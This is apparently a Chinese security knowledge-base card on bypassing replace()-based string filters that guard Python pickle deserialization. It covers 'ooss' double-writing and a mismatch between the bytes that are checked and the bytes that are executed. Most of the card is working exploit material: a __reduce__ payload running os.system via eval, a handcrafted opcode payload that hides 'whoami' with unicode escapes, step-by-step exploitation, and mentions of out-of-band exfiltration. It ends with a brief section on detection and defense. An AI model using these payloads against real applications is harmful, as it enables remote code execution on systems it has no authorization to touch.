---
id: web-python-deserialization-pickle-replace-waf-doublewrite-check-mismatch
title: Pickle 字符串替换型防护的两类绕过：删除 os 时双写 ooss 复还原，替换-检查不一致时把 o/s 操作码拼成 os 藏在被替换副本里
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-replace-filter-doublewrite-check-execute-mismatch-bypass
tags:
- python
- pickle
- deserialization
- waf-bypass
- replace
- double-write
- opcode
- blacklist
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1136
  verified_at: '2026-12-13T08:59:01+08:00'
  notes: 已对照全文与11张图片核对：删除型replace就地生效用ooss重叠双写还原os（ezpickle同源exp与env|tee写文件读回链路，图04与正文exp一致）；检查副本型replace生成a做R/i/o/b黑名单却反序列化原始ser_data，o与s操作码相邻藏进被替换片段，V的unicode转义隐藏命令中的o和i（图08 s操作码说明、图09 V转义opcode与图02/05执行输出佐证）；原理中替换扫描非重叠左到右的ooss推导正确；与既有pty-spawn/转义/INST-OBJ等卡仅related，独立价值为replace型过滤特有的双写与检查执行不一致；标题别名正文无比赛名与source字段；未声明组件版本未填affected_versions；confidence=high合理（原文有执行输出）
url: /docs/web/python/deserialization/web-python-deserialization-pickle-replace-waf-doublewrite-check-mismatch/
draft: false
kb_aliases:
- pickle replace 过滤绕过
- ooss 双写
- os 替换为空绕过
- R i o b 黑名单绕过
- 替换副本检查原串反序列化
- opcode 拼接 os 隐藏
- V unicode 编码绕黑名单
---

## 一句话结论

当 pickle 入口用字符串 `replace` 做防护时有两类可绕过的实现：一是对**将被反序列化的数据**删除危险子串（如 `data.replace(b'os', b'')`），用重叠双写 `ooss` 使删除后恰好还原出 `os`；二是对数据做一个替换后的**副本**去跑 opcode 黑名单（如 `a = data.replace(b'os', b'Os')` 后检查 `R/i/o/b`），却反序列化**原始数据**——把 `o`（OBJ）与 `s`（SETITEM）操作码按 `os` 相邻拼接，检查副本里该片段被替换成 `Os`，小写 `o` 从检查视野中消失，原串反序列化时照常执行命令；其余被禁字母再用 `V`/`\u` 或转义编码规避。

## 原理

- **替换发生在执行链上的两种位置**：
  - 就地删除型：`pickle.loads(base64.b64decode(payload).replace(b'os', b''))` —— 防护对最终反序列化字节生效，目标是删掉 `os` 模块名。
  - 检查副本型：`a = data.replace(b"builtin", b"BuIltIn").replace(b"os", b"Os").replace(b"bytes", b"Bytes"); if b'R' in a or b'i' in a or b'o' in a or b'b' in a: raise; pickle.loads(data)` —— 检查的 `a` 与实际解析的 `data` 不是同一份字节，属于过滤-执行不一致（TOCTOU/差分）。
- **删除型的双写原理**：`replace` 只做一遍、非重叠、从左到右的匹配。`ooss` 中 `os` 匹配在索引 1–2，被删后剩下索引 0 的 `o` 与索引 3 的 `s`，拼回 `os`。同理任意长度 >1 的删除型token 都可用重叠双写（`o`+`oss`）重建；单词符号长度 >1 才有效，单字符不能靠重叠还原。
- **检查副本型的三重条件**：
  1. 替换 `os→Os` 把载荷中所有相邻的 `o`+`s` 变成 `Os`。把 OBJ 操作码 `o` 紧接 SETITEM 操作码 `s` 写（`...\no s\n...`），或模块名本身是 `os`（`cos`），都会在检查副本里丢掉小写 `o`，从而通过 `b'o' in a` 检查；原串解析时 `o` 仍是 OBJ、`s` 仍是 SETITEM。
  2. 检查还禁 `R`、`i`、`b`，构造载荷时只用 `c`/`o`/`s`/`d`/`t`/`(` 等不在禁令内或已被替换隐藏的操作码；需要调用的函数用 `o`（OBJ）完成而非 `R`（REDUCE）。
  3. 命令字符串里仍可能含被禁字母（`whoami` 的 `o`/`i`），用协议 0 的 `V`（UNICODE）配合 `wh...` 写法把每个字符写成转义形式，检查副本中不出现这些字母，反序列化时 `V` 会解码成真实命令。
- **为什么最终能执行**：pickle 的 opcode 解析器只看原始字节；只要原始字节是合法 opcode 序列，命令就会在构建对象时通过 `o`（OBJ）调用 `os.system`/`eval` 等执行。防护检查的是被改写过的“影子数据”，对执行没有约束力。
- **无回显环境**：命令输出写到文件（如 `env|tee 1.txt`）再用站点的文件读取路由取回，或用 DNS/HTTP 外带；命令字符串同样用转义/编码规避过滤。

## 触发条件

- 应用存在用户可控的 `pickle.loads`/`Unpickler.load` 入口，并在其前后做基于 `replace` 的字符串级过滤（删除或替换危险子串后检查/执行）。
- 删除型：被删 token 长度大于 1、只替换一次且非递归；替换后的数据就是被反序列化的数据。
- 检查副本型：过滤用 `replace` 生成副本做 opcode/关键字黑名单，但反序列化用的是原始字节；禁用的是小写字节 `R/i/o/b` 等，替换规则恰好覆盖可用于隐藏 opcode 的片段（如 `os→Os`）。
- 目标环境允许 `os`/`eval` 等调用链，Python 3 兼容协议 0；无回显时能写文件或出网外带。

## 利用步骤

1. 读源码确认过滤实现：`replace` 的目标、替换值、被检查的对象（原文/副本）与真正传给 `pickle.loads` 的字节；列出被禁 opcode/关键字。
2. 删除型：把载荷里所有 `os` 写成 `ooss`（多字符 token 用重叠双写），使 `replace(b'os', b'')` 处理后还原出 `os`；用 `pickletools.dis` 验证处理后字节仍是合法 opcode。
3. 检查副本型：构造只用 `c`/`o`/`s`/`d`/`t` 的载荷，把 OBJ 的 `o` 与后续 SETITEM 的 `s` 紧挨着写（或利用模块名 `cos`），让替换规则把副本中的该片段改写掉；确保副本中不残留 `R/i/o/b`。
4. 命令字符串用 `Vo...` 之类的 Unicode 转义（或 `S` 的 `\x..` 转义）表示；注意十六进制码本身不要包含被禁字母。
5. 计算最终字节：若入口要求 base64，先编码；提交后观察回显/写文件/外带确认执行。
6. 若同时还有 `R i o b` 等 opcode 禁用（在副本上），继续用 `o`/`s` + `t`/`d` 组合替代，必要时用 `\x81` NEWOBJ 等其它已覆盖路径（见关联卡）。

## PoC

```python
# 场景一：删除型 replace(b'os', b'') 就地生效 —— 双写 ooss 还原 os
# server: pickle.loads(base64.b64decode(payload).replace(b'os', b''))
import pickle, base64
class A:
    def __reduce__(self):
        return eval, ("__import__('os').system('env|tee 1.txt')",)
payload = base64.b64encode(pickle.dumps(A()).replace(b'os', b'ooss'))
# 处理后字节中 'ooss' -> 'os'，eval 重新拼出 __import__('os')，输出写入 1.txt 再由文件读取路由取回

# 场景二：替换副本检查、原串反序列化 —— o/s 拼成 os 藏进被替换副本
# server:
#   a = data.replace(b"builtin", b"BuIltIn").replace(b"os", b"Os").replace(b"bytes", b"Bytes")
#   if b'R' in a or b'i' in a or b'o' in a or b'b' in a: raise ...
#   pickle.loads(data)
# payload（V 转义命令，o 与 s 相邻成 os；副本中 os->Os，检查不到小写 o）
opcode = b'''(S'key1'
S'var1'
S'key2'
S'var2'
dS'key2'
(cos
system
V\\u0077\\u0068\\u006f\\u0061\\u006d\\u0069
os.
'''
# 解析：MARK dict{d...} + 键'key2' + MARK + GLOBAL os.system + V 编码的 whoami + o(OBJ 调用) + s(SETITEM 收尾) + STOP
```

原文在无回显、不出网的环境中把 `env|tee 1.txt` 写入文件，再经站点的文件读取路由读出；另一题在 `/calc` 的 `replace(b'os',b'')` 中通过 `ooss` 双写把一个 `os` 还原后执行成功。

## 变体与关联

- **删除型变体**：被删 token 为 `system`/`popen`/`builtin` 等多字符时，同样用重叠双写（如 `systsystemem`→删一个 `system` 后剩 `system`）；若替换是“替换为其它串”而不是删除，则要让替换结果恰好拼回目标（等价于构造替换前后差异）。
- **检查副本型变体**：替换规则若是 `builtin→BuIltIn`，把 `i` 放在 `builtin` 中同样可从副本消失；核心是「找替换规则覆盖的字节片段，把被禁 opcode 塞进该片段」。
- **其它黑名单绕过**：`V`/`S` 转义隐藏关键字、`R` 被禁时用 `i`/`o`、BUILD `__setstate__`、`\x81` NEWOBJ + map 惰性迭代，均已由库内既有卡覆盖（`pickle-vs-string-escape-waf-bypass`、`pickle-inst-obj-reduce-filter-bypass`、`pickle-build-setstate-newobj-instance-rce`、`pickle-map-new-lazy-iterator-exec`），本卡只补充 replace 型过滤特有的双写与检查-执行不一致。
- **边界**：若防护在替换后重新解析并规范化 opcode（而非字符串检查）、或直接对 opcode 序列做白名单/禁用表校验，本卡手法失效；对数据做一次遍历式删除（如反复 replace 直到不再变化）也能封死双写。

## 检测与防御

- **根因防御**：不要用字符串 `replace` 处理序列化数据；pickle 不应接受不可信输入。必须使用时用严格 `find_class` 白名单（只允许具体业务类），并在反序列化后校验对象类型/字段。
- **实现修正**：若坚持做字符串过滤，检查对象与执行对象必须是同一份字节（先替换得到 `a` 并对 `a` 调用 `pickle.loads(a)`），且替换要循环到不动点；但字符串黑名单本质上不可靠，应改为 opcode 级解析校验。
- **检测特征**：载荷中出现重叠 token（`ooss`、`systsystemem` 等）；合法 pickle 中 `o`/`i`/`R` 操作码旁边紧跟可组成被替换子串的字节；`V`/`S` 中大量 `\u`/`\x` 转义；请求参数同时含 base64 与替换特征。
